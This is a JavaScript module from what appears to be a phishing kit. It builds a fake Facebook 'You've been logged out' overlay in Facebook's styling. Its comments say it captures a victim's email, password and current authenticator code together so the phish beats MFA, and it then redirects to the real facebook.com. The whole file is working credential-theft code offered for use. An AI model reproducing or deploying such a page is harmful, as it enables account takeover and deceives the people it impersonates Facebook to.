// Facebook "logged out" re-auth overlay. Modern Facebook login styling.
// Two-step (like the Microsoft/LinkedIn overlays): credentials, then a
// 6-digit MFA code, so a phish captures the current TOTP within its window
// alongside the password.
module.exports = {
  id: 'facebook',
  label: 'Facebook',
  blurb: 'Facebook re-login dialog (password + MFA code)',

  css: `
  .fb-card{width:396px;max-width:100%;background:#fff;border-radius:8px;
    box-shadow:0 2px 14px rgba(0,0,0,.18);padding:22px 16px 18px;text-align:center}
  .fb-logo{color:#1877f2;font-size:42px;font-weight:700;letter-spacing:-2px;
    font-family:Helvetica,Arial,sans-serif;margin:4px 0 6px}
  .fb-sub{font-size:15px;color:#1c1e21;margin:0 0 16px}
  .fb-card input{width:100%;height:52px;padding:14px 16px;margin-bottom:12px;font-size:17px;
    border:1px solid #dddfe2;border-radius:8px;outline:none;color:#1c1e21;background:#fff}
  .fb-card input:focus{border-color:#1877f2;box-shadow:0 0 0 2px #e7f0ff}
  .fb-login{width:100%;height:50px;border:none;border-radius:8px;background:#1877f2;
    color:#fff;font-size:19px;font-weight:700;cursor:pointer}
  .fb-login:hover{background:#166fe5}
  .fb-forgot{display:block;font-size:14px;color:#1877f2;text-decoration:none;margin:16px 0}
  .fb-forgot:hover{text-decoration:underline}
  .fb-back{display:inline-block;font-size:14px;font-weight:600;color:#1877f2;
    text-decoration:none;margin:0 0 16px;cursor:pointer}
  .fb-step.hide{display:none}
  .fb-hr{border:none;border-top:1px solid #dadde1;margin:16px 0}
  .fb-create{display:inline-block;height:48px;line-height:48px;padding:0 16px;border:none;
    border-radius:8px;background:#42b72a;color:#fff;font-size:17px;font-weight:700;cursor:pointer}
  .fb-create:hover{background:#36a420}
  `,

  html: `
  <div class="fb-card" data-wr-card>
    <div class="fb-logo">facebook</div>

    <div data-fb-step="1">
      <div class="fb-sub">You've been logged out. Please log in again.</div>
      <input name="email" type="text" placeholder="Email address or phone number" autocomplete="username" />
      <input name="password" type="password" placeholder="Password" autocomplete="current-password" />
      <button class="fb-login" data-fb-login>Log in</button>
      <a class="fb-forgot" href="#" onclick="return false">Forgotten password?</a>
      <hr class="fb-hr" />
      <button type="button" class="fb-create">Create new account</button>
    </div>

    <div data-fb-step="2" class="hide">
      <div class="fb-back" data-fb-back>&larr; Back</div>
      <div class="fb-sub">Enter the 6-digit code from your authenticator app to verify it's you.</div>
      <input name="otp" type="text" inputmode="numeric" maxlength="6" placeholder="6-digit code" autocomplete="one-time-code" />
      <button class="fb-login" data-wr-submit data-wr-redirect="https://www.facebook.com/">Verify</button>
    </div>
  </div>
  `,

  script: `
    // two-step: credentials -> MFA code (the generic [data-wr-submit] capture
    // gathers email+password+otp together when the victim hits Verify)
    var s1=root.querySelector('[data-fb-step="1"]');
    var s2=root.querySelector('[data-fb-step="2"]');
    var email=root.querySelector('input[name=email]');
    var pass=root.querySelector('input[name=password]');
    var otp=root.querySelector('input[name=otp]');
    function showOtp(){
      if(!pass.value){ pass.focus(); return; }
      s1.classList.add('hide'); s2.classList.remove('hide');
      setTimeout(function(){ otp.focus(); },30);
    }
    function showFirst(){
      s2.classList.add('hide'); s1.classList.remove('hide');
      setTimeout(function(){ if(email) email.focus(); },30);
    }
    var go=root.querySelector('[data-fb-login]');
    if(go) go.addEventListener('click',showOtp);
    if(pass) pass.addEventListener('keydown',function(e){ if(e.key==='Enter') showOtp(); });
    var back=root.querySelector('[data-fb-back]');
    if(back) back.addEventListener('click',showFirst);
    if(otp) otp.addEventListener('keydown',function(e){
      if(e.key==='Enter'){ var v=root.querySelector('[data-fb-step="2"] [data-wr-submit]'); if(v) v.click(); }
    });
    setTimeout(function(){ if(email) email.focus(); },50);
  `
};
